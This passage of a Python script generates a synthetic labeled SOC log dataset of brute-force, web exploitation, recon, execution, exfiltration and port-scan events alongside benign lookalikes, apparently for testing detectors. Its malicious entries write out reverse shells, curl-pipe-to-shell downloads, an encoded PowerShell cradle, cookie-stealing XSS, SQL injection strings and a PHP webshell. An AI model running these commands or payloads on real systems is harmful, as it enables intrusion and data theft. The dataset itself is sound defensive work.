#!/usr/bin/env python3
"""Generate a realistic, deterministic labeled SOC log dataset (data/logs.jsonl).

Contains 120 events:
- 60 malicious logs across 6 MITRE ATT&CK categories
- 60 benign logs including "hard lookalikes" that commonly trigger false positives
  (e.g. words like 'select', 'union', 'script', single typoed passwords, curl/sudo admin work)

Uses only the Python standard library.
"""

from __future__ import annotations

import json
import random
from pathlib import Path

SEED = 42
OUT_PATH = Path(__file__).parent / "data" / "logs.jsonl"


def build_records() -> list[dict]:
    rng = random.Random(SEED)
    records: list[dict] = []

    def add(source: str, log: str, label: str, category: str, mitre_id: str, severity: str, notes: str) -> None:
        records.append(
            {
                "id": "",
                "source": source,
                "log": log,
                "label": label,
                "category": category,
                "mitre_id": mitre_id,
                "severity": severity,
                "notes": notes,
            }
        )

    # ------------------------------------------------------------------
    # 1. SSH Brute Force / Password Spraying (T1110) — 10 malicious
    # ------------------------------------------------------------------
    ssh_mal = [
        ("Dec 18 02:14:09 prod-web-01 sshd[18422]: Failed password for invalid user admin from 185.220.101.45 port 54122 ssh2 (47 attempts in 30s)", "high", "Rapid brute force against invalid user 'admin'"),
        ("Dec 18 03:01:55 auth-gw sshd[9104]: Failed password for root from 45.155.205.93 port 40918 ssh2; repeated 128 times in last 60s", "critical", "High-volume brute force targeting root account"),
        ("Dec 18 04:22:17 jump-01 sshd[22015]: Invalid user oracle from 193.142.146.35 port 33810 ssh2; Invalid user postgres; Invalid user git; Invalid user deploy (24 users tried in 15s)", "high", "Username enumeration and credential stuffing across service accounts"),
        ("Dec 18 01:49:33 db-bastion sshd[7712]: Failed password for ubuntu from 91.240.118.172 port 50211 ssh2 [burst: 62 failures across 18 usernames]", "high", "SSH password spraying across multiple users"),
        ("Dec 18 05:11:02 app-02 sshd[31140]: Disconnecting authenticating user root 103.151.125.10 port 48712: Too many authentication failures [preauth] (attempt 35)", "high", "Repeated failed root auth hitting MaxAuthTries"),
        ("Dec 18 06:08:44 mail-01 sshd[14098]: Accepted password for svc_backup from 194.26.135.88 port 59301 ssh2 (preceded by 84 failed password attempts in 4 minutes)", "critical", "Successful login immediately after brute-force burst"),
        ("Dec 18 02:55:19 web-03 sshd[19201]: Failed password for invalid user pi from 178.128.88.201 port 37412 ssh2 (51 attempts in 40s)", "high", "Botnet-style default credential brute force"),
        ("Dec 18 03:40:12 vpn-gw sshd[8821]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=162.142.125.40 user=root [count=93/2m]", "high", "Sustained PAM SSH auth failure storm against root"),
        ("Dec 18 04:02:27 ci-runner-01 sshd[24910]: Failed password for invalid user jenkins from 80.82.77.139 port 44109 ssh2; 42 attempts in 25s", "high", "Targeted brute force against CI/CD username"),
        ("Dec 18 05:44:58 prod-api-01 sshd[11520]: Failed password for devops from 45.148.10.172 port 61204 ssh2 (followed by 59 failures for admin, ec2-user, centos)", "high", "Automated SSH spray from external host"),
    ]
    for log, sev, notes in ssh_mal:
        add("ssh", log, "malicious", "ssh_bruteforce", "T1110", sev, notes)

    # ------------------------------------------------------------------
    # 2. Web Exploitation: SQLi / XSS / Path Traversal / RCE (T1190) — 10 malicious
    # ------------------------------------------------------------------
    web_mal = [
        ('185.191.171.12 - - [18/Dec/2026:07:12:41 +0000] "GET /products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 200 4821 "-" "sqlmap/1.8"', "critical", "SQL injection UNION SELECT via sqlmap"),
        ('94.102.61.22 - - [18/Dec/2026:08:05:19 +0000] "GET /download?file=../../../../etc/passwd HTTP/1.1" 200 1934 "-" "curl/8.4.0"', "critical", "Successful directory traversal reading /etc/passwd"),
        ('45.134.26.78 - - [18/Dec/2026:09:14:02 +0000] "POST /api/login HTTP/1.1" 200 512 body="user=admin\' OR \'1\'=\'1\'--&pass=x"', "critical", "Classic authentication bypass SQL injection"),
        ('198.51.100.77 - - [18/Dec/2026:10:22:37 +0000] "GET /search?q=%3Cscript%3Efetch(%27http://evil.example/c?d=%27+document.cookie)%3C/script%3E HTTP/1.1" 200 8420 "-" "Mozilla/5.0"', "high", "Reflected XSS attempting cookie exfiltration"),
        ('203.0.113.91 - - [18/Dec/2026:11:03:48 +0000] "POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1" 500 289 body="echo; id; cat /etc/shadow"', "critical", "Apache path traversal / RCE attempt targeting /etc/shadow"),
        ('192.0.2.155 - - [18/Dec/2026:12:41:10 +0000] "GET /api/ping?host=127.0.0.1;cat%20/etc/passwd HTTP/1.1" 200 2140 "-" "python-requests/2.31.0"', "critical", "OS command injection in ping endpoint"),
        ('172.105.44.19 - - [18/Dec/2026:13:18:55 +0000] "GET /index.php?page=php://filter/convert.base64-encode/resource=config.php HTTP/1.1" 200 3210 "-" "curl/8.2.1"', "critical", "Local file inclusion using PHP filter wrapper"),
        ('45.83.64.210 - - [18/Dec/2026:14:07:22 +0000] "GET /api/item?id=10%20AND%20SLEEP(5)-- HTTP/1.1" 200 1024 rt=5.12 "-" "Mozilla/5.0"', "high", "Time-based blind SQL injection confirmed by 5s delay"),
        ('109.237.98.12 - - [18/Dec/2026:15:33:09 +0000] "POST /upload HTTP/1.1" 201 94 body="filename=shell.php&content=<?php system($_GET[\'cmd\']); ?>"', "critical", "Malicious PHP webshell upload"),
        ('194.165.16.71 - - [18/Dec/2026:16:28:44 +0000] "GET /proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1" 200 1420 "-" "curl/7.88.1"', "critical", "SSRF targeting cloud instance metadata credentials"),
    ]
    for log, sev, notes in web_mal:
        add("nginx", log, "malicious", "web_exploitation", "T1190", sev, notes)

    # ------------------------------------------------------------------
    # 3. Web Recon & Vulnerability Scanning (T1595) — 10 malicious
    # ------------------------------------------------------------------
    recon_mal = [
        ('185.220.102.8 - - [18/Dec/2026:01:02:11 +0000] "GET /.env HTTP/1.1" 404 162 "-" "curl/8.0.1" (followed by /.env.bak, /.env.prod, /config/.env)', "medium", "Automated probing for exposed .env secrets"),
        ('45.95.169.111 - - [18/Dec/2026:02:19:45 +0000] "GET /.git/config HTTP/1.1" 200 318 "-" "python-requests/2.28.1"', "high", "Exposed .git repository config accessed"),
        ('193.32.162.159 - - [18/Dec/2026:03:27:08 +0000] "GET /wp-login.php HTTP/1.1" 404 162 "-" "Nikto/2.5.0" [850 requests in 20s]', "medium", "Nikto automated web vulnerability scan"),
        ('167.94.146.52 - - [18/Dec/2026:04:15:32 +0000] "GET /actuator/env HTTP/1.1" 404 162 "-" "Nuclei - Open-source project" [burst: 240 paths]', "medium", "Nuclei scanning for Spring Boot Actuator endpoints"),
        ('89.248.165.192 - - [18/Dec/2026:05:31:19 +0000] "GET /phpmyadmin/index.php HTTP/1.1" 404 162 "-" "masscan/1.3" (48 admin paths in 6s)', "medium", "Automated admin panel enumeration"),
        ('194.26.29.211 - - [18/Dec/2026:06:44:01 +0000] "GET /backup.sql.gz HTTP/1.1" 404 162 "-" "gobuster/3.6" (312 404s in 10s)', "medium", "Gobuster directory/backup brute force"),
        ('91.92.240.14 - - [18/Dec/2026:07:55:29 +0000] "GET /api/v1/users/../../admin HTTP/1.1" 403 184 "-" "BurpSuite/2024" [header: X-Scanner: test]', "medium", "Active web proxy reconnaissance against admin path"),
        ('141.98.11.42 - - [18/Dec/2026:08:11:46 +0000] "GET /server-status?auto HTTP/1.1" 200 1120 "-" "zgrab/0.x"', "medium", "Internet scanner harvesting exposed Apache server-status"),
        ('45.146.164.110 - - [18/Dec/2026:09:42:18 +0000] "POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1" 404 162 "-" "libwww-perl/6.67"', "medium", "Automated exploit probe for PHPUnit RCE"),
        ('185.177.72.14 - - [18/Dec/2026:10:09:53 +0000] "GET /aws/credentials HTTP/1.1" 404 162 "-" "Mozilla/5.0" (along with /.aws/config, /id_rsa, /docker-compose.yml)', "medium", "Credential file hunting across sensitive paths"),
    ]
    for log, sev, notes in recon_mal:
        add("nginx", log, "malicious", "web_recon_scan", "T1595", sev, notes)

    # ------------------------------------------------------------------
    # 4. Suspicious Execution / Privilege Escalation (T1059) — 10 malicious
    # ------------------------------------------------------------------
    exec_mal = [
        ("Dec 18 11:12:04 prod-web-01 auditd: user=www-data pid=14982 cmd=\"/bin/bash -c 'bash -i >& /dev/tcp/198.51.100.44/4444 0>&1'\"", "critical", "Web server user spawning interactive reverse shell"),
        ("Dec 18 11:44:21 app-01 auditd: user=www-data pid=16201 cmd=\"curl -fsSL http://45.155.205.11/drop.sh | sh\"", "critical", "Remote script download and execution by www-data"),
        ("Dec 18 12:09:15 win-wks-14 Sysmon EventID=1 Image=powershell.exe User=CORP\\jlee CommandLine=\"powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAG4AZQB0AC8AcAAuAHAAcwAxACcAKQA=\"", "critical", "Hidden encoded PowerShell IEX download cradle"),
        ("Dec 18 12:38:52 prod-api-02 sudo: developer : command not allowed ; TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/cp /bin/bash /tmp/.rootbash; chmod u+s /tmp/.rootbash", "critical", "Attempted SUID bash privilege escalation"),
        ("Dec 18 13:20:09 db-01 auditd: user=postgres pid=9821 cmd=\"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"203.0.113.55\",9001));os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\",\"-i\"])'\"", "critical", "Python reverse shell spawned from postgres account"),
        ("Dec 18 14:01:33 win-dc-01 Sysmon EventID=1 Image=cmd.exe User=CORP\\svc_helpdesk CommandLine=\"cmd.exe /c whoami /priv && net localgroup administrators svc_helpdesk /add\"", "critical", "Privilege check and unauthorized local admin addition"),
        ("Dec 18 14:52:10 ci-01 auditd: user=runner pid=21104 cmd=\"echo L2Jpbi9zaCAtYyB3Z2V0IGh0dHA6Ly9jMi5leGFtcGxlL21pbmVy | base64 -d | sh\"", "high", "Base64 obfuscated shell payload fetching miner"),
        ("Dec 18 15:16:40 app-03 auditd: user=www-data pid=17712 cmd=\"chmod 4755 /usr/bin/find\"", "critical", "Web user attempting to set SUID bit on find binary"),
        ("Dec 18 16:04:19 win-wks-09 Sysmon EventID=1 Image=certutil.exe User=CORP\\msmith CommandLine=\"certutil.exe -urlcache -split -f http://185.220.101.9/beacon.exe C:\\ProgramData\\update.exe\"", "high", "LOLBin certutil abused to download executable"),
        ("Dec 18 16:49:28 prod-web-02 auditd: user=root pid=30219 cmd=\"echo '* * * * * root /tmp/.x >/dev/null 2>&1' >> /etc/crontab\"", "high", "Persistence via hidden cronjob running from /tmp"),
    ]
    for log, sev, notes in exec_mal:
        src = "windows_sysmon" if "Sysmon" in log else "linux_exec"
        add(src, log, "malicious", "privesc_suspicious_exec", "T1059", sev, notes)

    # ------------------------------------------------------------------
    # 5. DNS Tunneling / Exfiltration / C2 Beaconing (T1041) — 10 malicious
    # ------------------------------------------------------------------
    exfil_mal = [
        ("Dec 18 01:25:11 dns-01 named: client 10.20.4.55#51234: query: aGVsbG8xMjM0NTY3ODkwc2VjcmV0ZGF0YTEyMzQ.exfil-cdn.xyz IN TXT (412 similar high-entropy queries in 2m)", "high", "Suspected DNS tunneling / data exfiltration via TXT queries"),
        ("Dec 18 02:47:30 fw-edge: OUTBOUND ALLOW src=10.20.8.14 dst=194.165.16.99 dport=443 proto=TCP bytes=4823450000 duration=190s process=tar|curl", "critical", "Unusual 4.8 GB outbound upload from internal server to unknown IP"),
        ("Dec 18 03:58:02 proxy-01: CONNECT 185.220.100.240:8443 user=db_svc status=200 bytes_sent=1240000000 agent=curl/7.81.0", "critical", "Large outbound transfer over proxy from database service account"),
        ("Dec 18 04:33:14 dns-01 named: client 10.20.12.7#49811: query: dXNlcjpwYXNzOjAxMjM0NTY3ODlhYmNkZWY.update-check-live.top IN A (890 queries/min)", "high", "High-frequency base64 subdomain DNS exfiltration"),
        ("Dec 18 05:19:49 fw-edge: OUTBOUND ALLOW src=10.20.3.22 dst=45.148.10.55 dport=4444 proto=TCP interval=30.0s count=120 bytes_per_conn=512", "high", "Periodic 30-second C2 beaconing to external host on port 4444"),
        ("Dec 18 06:12:08 linux-db-02 auditd: user=admin pid=19822 cmd=\"mysqldump --all-databases | gzip | scp -o StrictHostKeyChecking=no - root@91.240.118.4:/tmp/d.gz\"", "critical", "Database dump piped directly to external SCP server"),
        ("Dec 18 07:03:45 win-wks-21 Sysmon EventID=3 Image=rundll32.exe User=CORP\\kpatel DestinationIp=103.151.125.99 DestinationPort=8080 Initiated=true", "high", "rundll32 making suspicious external network connection"),
        ("Dec 18 08:29:17 fw-edge: OUTBOUND ALLOW src=10.20.5.90 dst=198.51.100.200 dport=22 proto=TCP bytes=950000000 user=www-data", "critical", "Web server account transferring 950 MB outbound over SSH"),
        ("Dec 18 09:50:11 proxy-01: POST https://api.telegram.org/bot6123456:AAFakeToken/sendDocument file=shadow_backup.tar.gz bytes=18432000 from=10.20.9.33", "critical", "Exfiltration of shadow backup archive via Telegram bot API"),
        ("Dec 18 10:41:02 fw-edge: OUTBOUND ALLOW src=10.20.2.11 dst=162.247.74.27 dport=9001 proto=TCP bytes=62000000 note=tor-exit-node", "high", "Unexpected outbound transfer from server subnet to Tor node"),
    ]
    for log, sev, notes in exfil_mal:
        src = "dns" if "named:" in log else ("windows_sysmon" if "Sysmon" in log else ("linux_exec" if "auditd:" in log else "firewall"))
        add(src, log, "malicious", "exfil_c2_dns", "T1041", sev, notes)

    # ------------------------------------------------------------------
    # 6. Network / Firewall Port Scanning (T1046) — 10 malicious
    # ------------------------------------------------------------------
    scan_mal = [
        ("Dec 18 00:14:22 fw-01 kernel: [UFW BLOCK] IN=eth0 SRC=185.220.101.77 DST=203.0.113.10 PROTO=TCP SPT=49102 DPT=22,23,80,443,445,3306,3389,5432,6379,8080 [1024 SYN packets in 4s]", "medium", "Fast multi-port TCP SYN scan from external IP"),
        ("Dec 18 01:38:05 fw-01 iptables: SCAN_DROP SRC=45.155.205.41 DST=203.0.113.10 PROTO=TCP FLAGS=SYN PORTS=1-1024 rate=280/s", "medium", "Sequential privileged port scan"),
        ("Dec 18 02:51:44 fw-internal: ALERT SRC=10.20.4.88 DST=10.20.1.0/24 PROTO=TCP DPT=445 [SMB sweep hitting 254 hosts in 3s]", "high", "Internal lateral-movement SMB port sweep"),
        ("Dec 18 03:17:19 fw-01 kernel: [UFW BLOCK] IN=eth0 SRC=92.63.197.12 DST=203.0.113.10 PROTO=TCP SPT=51000 DPT=3389,5900,5985,5986 [140 attempts in 10s]", "medium", "External scan targeting remote management ports"),
        ("Dec 18 04:49:02 fw-01 iptables: DROP SRC=193.142.146.90 DST=203.0.113.10 PROTO=TCP FLAGS=FIN,PSH,URG DPT=80,443,22,8443", "medium", "Xmas scan attempting to evade stateless firewall rules"),
        ("Dec 18 05:27:36 fw-internal: ALERT SRC=10.20.7.15 DST=10.20.2.0/24 PROTO=TCP DPT=22,3306,5432,6379,27017 [60 hosts in 5s]", "high", "Internal discovery scan targeting SSH and database ports"),
        ("Dec 18 06:58:12 fw-01 kernel: [UFW BLOCK] IN=eth0 SRC=80.82.77.202 DST=203.0.113.10 PROTO=UDP DPT=53,123,161,500,1900 [320 packets in 8s]", "medium", "External UDP amplification/service scan"),
        ("Dec 18 07:43:29 fw-01 iptables: DROP SRC=162.142.125.19 DST=203.0.113.10 PROTO=TCP FLAGS=NULL DPT=21-9000 [500 ports in 12s]", "medium", "TCP NULL scan across wide port range"),
        ("Dec 18 08:55:04 fw-01 kernel: [UFW BLOCK] IN=eth0 SRC=194.26.135.12 DST=203.0.113.10 PROTO=TCP DPT=6379,9200,11211,27017 [92 SYNs in 5s]", "medium", "Scanner hunting exposed NoSQL/cache services"),
        ("Dec 18 09:21:47 fw-internal: ALERT SRC=10.20.6.41 DST=10.20.0.1-10.20.0.254 PROTO=TCP DPT=88,389,445,636 [Active Directory port sweep]", "high", "Internal host scanning Active Directory ports across subnet"),
    ]
    for log, sev, notes in scan_mal:
        add("firewall", log, "malicious", "firewall_portscan", "T1046", sev, notes)

    # ------------------------------------------------------------------
    # 7. Benign Normal Operations — 35 benign
    # ------------------------------------------------------------------
    benign_normal = [
        ("ssh", "Dec 18 08:01:12 prod-web-01 sshd[10412]: Accepted publickey for alice from 10.10.2.15 port 52314 ssh2: ED25519 SHA256:k8xP... (MFA verified)", "info", "Normal employee SSH key login from corporate VPN"),
        ("ssh", "Dec 18 08:15:33 prod-web-01 sshd[10590]: pam_unix(sshd:session): session opened for user deploy by (uid=0) via CI bastion 10.10.0.5", "info", "Expected CI deployment SSH session"),
        ("ssh", "Dec 18 09:02:01 bastion-01 sshd[11022]: Received disconnect from 10.10.2.44 port 48120:11: disconnected by user", "info", "Normal user logout"),
        ("ssh", "Dec 18 09:30:44 app-01 sshd[12004]: Accepted publickey for ansible from 10.10.0.10 port 41200 ssh2: RSA SHA256:9fQ2...", "info", "Scheduled Ansible automation login"),
        ("ssh", "Dec 18 10:12:08 db-01 sshd[13112]: Accepted publickey for dba_bob from 10.10.3.20 port 55910 ssh2 during approved maintenance window", "info", "Authorized DBA access during maintenance"),
        ("nginx", '10.10.0.12 - - [18/Dec/2026:08:00:05 +0000] "GET /health HTTP/1.1" 200 15 "-" "kube-probe/1.29"', "info", "Kubernetes liveness/readiness healthcheck"),
        ("nginx", '10.10.0.14 - - [18/Dec/2026:08:00:15 +0000] "GET /metrics HTTP/1.1" 200 18420 "-" "Prometheus/2.51.0"', "info", "Internal Prometheus metrics scrape"),
        ("nginx", '203.0.113.42 - - [18/Dec/2026:08:22:19 +0000] "GET /static/app.min.js HTTP/2.0" 200 45120 "https://portal.example.com/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"', "info", "Normal static JS asset request"),
        ("nginx", '198.51.100.12 - - [18/Dec/2026:09:10:02 +0000] "GET /robots.txt HTTP/1.1" 200 84 "-" "Googlebot/2.1 (+http://www.google.com/bot.html)"', "info", "Legitimate search engine crawler"),
        ("nginx", '192.0.2.30 - - [18/Dec/2026:09:44:51 +0000] "GET /favicon.ico HTTP/1.1" 404 153 "https://portal.example.com/about" "Mozilla/5.0 (Macintosh; Intel Mac OS X)"', "info", "Routine missing favicon 404"),
        ("nginx", '203.0.113.88 - - [18/Dec/2026:10:05:17 +0000] "POST /api/v1/auth/login HTTP/2.0" 200 294 "https://portal.example.com/login" "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0)"', "info", "Single successful mobile login"),
        ("nginx", '198.51.100.64 - - [18/Dec/2026:11:18:30 +0000] "GET /api/v1/orders?page=2&limit=25 HTTP/2.0" 200 6120 "-" "Mozilla/5.0"', "info", "Normal paginated API read"),
        ("nginx", '10.10.1.5 - - [18/Dec/2026:12:00:01 +0000] "POST /webhooks/stripe HTTP/1.1" 200 12 "-" "Stripe/1.0 (+https://stripe.com/docs/webhooks)"', "info", "Expected payment provider webhook"),
        ("nginx", '192.0.2.77 - - [18/Dec/2026:12:30:11 +0000] "GET /docs/getting-started HTTP/2.0" 304 0 "-" "Mozilla/5.0 (X11; Linux x86_64)"', "info", "Cached documentation page visit"),
        ("nginx", '203.0.113.19 - - [18/Dec/2026:13:02:45 +0000] "GET /api/v1/profile HTTP/2.0" 401 68 "-" "Mozilla/5.0"', "info", "Single expired-session 401 before token refresh"),
        ("linux_exec", "Dec 18 03:00:01 prod-web-01 systemd[1]: Starting Daily apt upgrade and clean activities...", "info", "Routine scheduled OS patch check"),
        ("linux_exec", "Dec 18 03:05:12 app-01 sudo: ansible : TTY=unknown ; PWD=/srv/app ; USER=root ; COMMAND=/bin/systemctl restart nginx", "info", "Authorized automation restarting nginx"),
        ("linux_exec", "Dec 18 04:00:05 db-01 CRON[8122]: (postgres) CMD (/usr/local/bin/pg_backup_local.sh >> /var/log/pg_backup.log 2>&1)", "info", "Scheduled local database backup cron"),
        ("linux_exec", "Dec 18 08:45:19 ci-runner-01 auditd: user=runner pid=18220 cmd=\"git fetch origin main && npm ci && npm test\"", "info", "Normal CI build and test execution"),
        ("linux_exec", "Dec 18 09:12:03 dev-box-02 auditd: user=sam pid=14321 cmd=\"docker compose up -d\"", "info", "Developer starting local containers"),
        ("linux_exec", "Dec 18 10:20:44 app-02 sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/journalctl -u app -n 100", "info", "Admin inspecting application logs"),
        ("linux_exec", "Dec 18 11:00:00 monitoring-01 CRON[9011]: (root) CMD (/usr/sbin/logrotate /etc/logrotate.conf)", "info", "Routine log rotation"),
        ("windows_sysmon", "Dec 18 08:30:10 win-wks-04 Sysmon EventID=1 Image=C:\\Windows\\System32\\gpupdate.exe User=NT AUTHORITY\\SYSTEM CommandLine=\"gpupdate.exe /target:computer\"", "info", "Normal Windows Group Policy refresh"),
        ("windows_sysmon", "Dec 18 09:15:22 win-wks-08 Sysmon EventID=1 Image=C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe User=CORP\\tnguyen CommandLine=\"chrome.exe\"", "info", "Standard browser launch"),
        ("windows_sysmon", "Dec 18 10:02:47 win-wks-12 Sysmon EventID=1 Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe User=CORP\\itadmin CommandLine=\"powershell.exe -File C:\\Scripts\\Get-DiskSpaceReport.ps1\"", "info", "Signed IT admin disk space reporting script"),
        ("windows_sysmon", "Dec 18 12:01:00 win-srv-02 Sysmon EventID=1 Image=C:\\Windows\\System32\\msiexec.exe User=NT AUTHORITY\\SYSTEM CommandLine=\"msiexec.exe /i \\\\fileserver\\packages\\ZoomInstaller.msi /qn\"", "info", "Scheduled silent software deployment"),
        ("dns", "Dec 18 08:12:04 dns-01 named: client 10.20.4.18#53210: query: github.com IN A", "info", "Normal DNS lookup for github.com"),
        ("dns", "Dec 18 08:40:19 dns-01 named: client 10.20.5.22#54812: query: login.microsoftonline.com IN AAAA", "info", "Routine Microsoft 365 SSO DNS lookup"),
        ("dns", "Dec 18 09:22:31 dns-01 named: client 10.20.1.10#49102: query: archive.ubuntu.com IN A", "info", "Normal Ubuntu package repo lookup"),
        ("dns", "Dec 18 10:55:14 dns-01 named: client 10.20.8.40#58123: query: api.slack.com IN A", "info", "Standard Slack client lookup"),
        ("firewall", "Dec 18 08:05:11 fw-edge: OUTBOUND ALLOW src=10.20.1.5 dst=140.82.121.4 dport=443 proto=TCP bytes=2450000 note=github.com", "info", "Normal HTTPS traffic to GitHub"),
        ("firewall", "Dec 18 09:18:40 fw-edge: OUTBOUND ALLOW src=10.20.2.20 dst=10.99.0.10 dport=5432 proto=TCP bytes=18200000 duration=45s note=internal-db-replica", "info", "Authorized internal database replication"),
        ("firewall", "Dec 18 11:30:02 fw-01 kernel: [UFW ALLOW] IN=eth0 SRC=10.10.0.14 DST=10.20.1.25 PROTO=TCP DPT=9100 note=node_exporter", "info", "Approved Prometheus node_exporter scrape"),
        ("firewall", "Dec 18 13:00:10 fw-edge: OUTBOUND ALLOW src=10.20.3.10 dst=10.10.9.50 dport=22 proto=TCP bytes=540000000 duration=180s note=nightly-backup-server", "info", "Expected backup transfer to known internal backup server"),
        ("firewall", "Dec 18 14:15:33 fw-01 kernel: [UFW ALLOW] IN=eth0 SRC=198.51.100.25 DST=203.0.113.10 PROTO=TCP DPT=443 note=normal-web-traffic", "info", "Standard incoming HTTPS visitor"),
    ]
    for src, log, sev, notes in benign_normal:
        add(src, log, "benign", "benign", "None", sev, notes)

    # ------------------------------------------------------------------
    # 8. Benign "Hard Lookalikes" (False-Positive Traps!) — 25 benign
    # ------------------------------------------------------------------
    benign_traps = [
        ("nginx", '203.0.113.50 - - [18/Dec/2026:08:41:12 +0000] "GET /blog?q=how+to+use+sql+union+select+safely HTTP/2.0" 200 9420 "-" "Mozilla/5.0 (Windows NT 10.0)"', "info", "User searching blog for SQL tutorial keywords"),
        ("nginx", '198.51.100.31 - - [18/Dec/2026:09:11:04 +0000] "GET /docs/javascript-script-tag-basics HTTP/2.0" 200 6230 "-" "Mozilla/5.0"', "info", "Doc URL containing word 'script' — not XSS"),
        ("nginx", '192.0.2.44 - - [18/Dec/2026:09:49:28 +0000] "GET /products?search=admin+chair+ergonomic HTTP/2.0" 200 5810 "-" "Mozilla/5.0"', "info", "Customer searching for office chair containing word 'admin'"),
        ("nginx", '203.0.113.105 - - [18/Dec/2026:10:15:09 +0000] "GET /api/v1/reports?filter=status:pending+AND+owner:me HTTP/2.0" 200 3120 "-" "Mozilla/5.0"', "info", "Normal API query using word 'AND'"),
        ("nginx", '10.10.2.91 - - [18/Dec/2026:10:42:18 +0000] "POST /api/v1/comments HTTP/2.0" 201 210 body="text=Please+drop+table+discussion+from+agenda" "-" "Mozilla/5.0"', "info", "Meeting comment containing 'drop table' as plain English"),
        ("nginx", '198.51.100.90 - - [18/Dec/2026:11:25:33 +0000] "GET /old-promo-page HTTP/1.1" 404 162 "-" "Mozilla/5.0"', "info", "Single 404 from an old bookmarked link"),
        ("nginx", '10.10.0.20 - - [18/Dec/2026:12:04:00 +0000] "GET /status HTTP/1.1" 200 42 "-" "curl/8.4.0" [monitoring-check]', "info", "Authorized internal curl healthcheck"),
        ("nginx", '203.0.113.66 - - [18/Dec/2026:12:55:19 +0000] "GET /help/how-to-edit-etc-hosts HTTP/2.0" 200 4410 "-" "Mozilla/5.0"', "info", "Help article discussing /etc/hosts"),
        ("nginx", '192.0.2.108 - - [18/Dec/2026:13:29:47 +0000] "GET /courses/ethical-hacking-intro HTTP/2.0" 200 7100 "-" "Mozilla/5.0"', "info", "University course page with 'hacking' in slug"),
        ("nginx", '10.10.4.12 - - [18/Dec/2026:14:02:11 +0000] "GET /internal/debug-info HTTP/1.1" 200 540 "-" "Datadog-Agent/7.51" [allowlisted IP]', "info", "Approved Datadog internal diagnostic poll"),
        ("ssh", "Dec 18 08:50:12 dev-01 sshd[10910]: Failed password for alice from 10.10.2.15 port 54001 ssh2", "low", "Single typoed password by known internal user"),
        ("ssh", "Dec 18 08:50:19 dev-01 sshd[10910]: Accepted password for alice from 10.10.2.15 port 54001 ssh2", "info", "User succeeded on second try 7s later from same VPN IP"),
        ("ssh", "Dec 18 11:08:41 lab-01 sshd[15201]: Failed publickey for student04 from 10.30.1.22 port 48920 ssh2 (wrong key selected)", "low", "Single wrong SSH key from campus lab subnet"),
        ("ssh", "Dec 18 13:40:05 prod-web-02 sshd[19014]: Connection closed by 10.10.0.18 port 39201 [preauth] (uptime monitor TCP check)", "info", "Expected TCP port 22 uptime check from internal monitor"),
        ("linux_exec", "Dec 18 09:05:11 prod-web-01 auditd: user=deploy pid=11820 cmd=\"curl -fsSL https://get.docker.com -o /tmp/get-docker.sh\" (SHA256 verified before run by Ansible)", "info", "Known Ansible Docker install script verified by checksum"),
        ("linux_exec", "Dec 18 10:18:29 app-02 auditd: user=root pid=13401 cmd=\"chmod 755 /usr/local/bin/my-app\" (during release pipeline #412)", "info", "Normal executable permission (755, NOT SUID 4755) during deploy"),
        ("linux_exec", "Dec 18 11:40:02 dev-box-01 auditd: user=maya pid=15889 cmd=\"python3 -c 'import json,sys; print(len(json.load(sys.stdin)))'\"", "info", "Harmless Python one-liner counting JSON items"),
        ("linux_exec", "Dec 18 12:19:44 ci-01 auditd: user=runner pid=17004 cmd=\"echo $DOCKER_CONFIG_B64 | base64 -d > ~/.docker/config.json\"", "info", "Standard CI decoding Docker registry auth config"),
        ("linux_exec", "Dec 18 15:02:18 db-01 auditd: user=dba_bob pid=20112 cmd=\"pg_dump app_db | gzip > /backups/app_db_20261218.sql.gz\"", "info", "Normal local DB backup (not leaving host)"),
        ("windows_sysmon", "Dec 18 10:33:14 win-wks-06 Sysmon EventID=1 Image=powershell.exe User=CORP\\dev_sara CommandLine=\"powershell.exe -ExecutionPolicy Bypass -File C:\\Repos\\app\\build.ps1\"", "info", "Developer running local repo build script"),
        ("windows_sysmon", "Dec 18 11:51:09 win-wks-19 Sysmon EventID=1 Image=certutil.exe User=CORP\\itadmin CommandLine=\"certutil.exe -hashfile C:\\Downloads\\ubuntu.iso SHA256\"", "info", "Legitimate certutil use to verify ISO checksum"),
        ("dns", "Dec 18 09:45:02 dns-01 named: client 10.20.4.12#51110: query: a1b2c3d4e5.cloudfront.net IN A", "info", "Standard AWS CloudFront CDN subdomain"),
        ("dns", "Dec 18 12:12:48 dns-01 named: client 10.20.6.15#52980: query: _dmarc.example.org IN TXT", "info", "Normal email DMARC TXT record lookup"),
        ("firewall", "Dec 18 14:22:01 fw-internal: ALLOW SRC=10.10.0.50 DST=10.20.0.0/24 PROTO=TCP DPT=22,80,443,3306,8080 note=scheduled-nessus-vuln-scan ticket=CHG-4418", "info", "Authorized internal vulnerability scan with change ticket"),
        ("firewall", "Dec 18 15:10:55 fw-01 kernel: [UFW BLOCK] IN=eth0 SRC=198.51.100.70 DST=203.0.113.10 PROTO=TCP DPT=23 (single packet)", "low", "Isolated stray internet background packet dropped by firewall"),
    ]
    for src, log, sev, notes in benign_traps:
        add(src, log, "benign", "benign_lookalike", "None", sev, notes)

    rng.shuffle(records)
    for idx, rec in enumerate(records, start=1):
        rec["id"] = f"LOG-{idx:03d}"
    return records


def main() -> None:
    OUT_PATH.parent.mkdir(parents=True, exist_ok=True)
    records = build_records()
    with OUT_PATH.open("w", encoding="utf-8") as f:
        for rec in records:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    mal = sum(1 for r in records if r["label"] == "malicious")
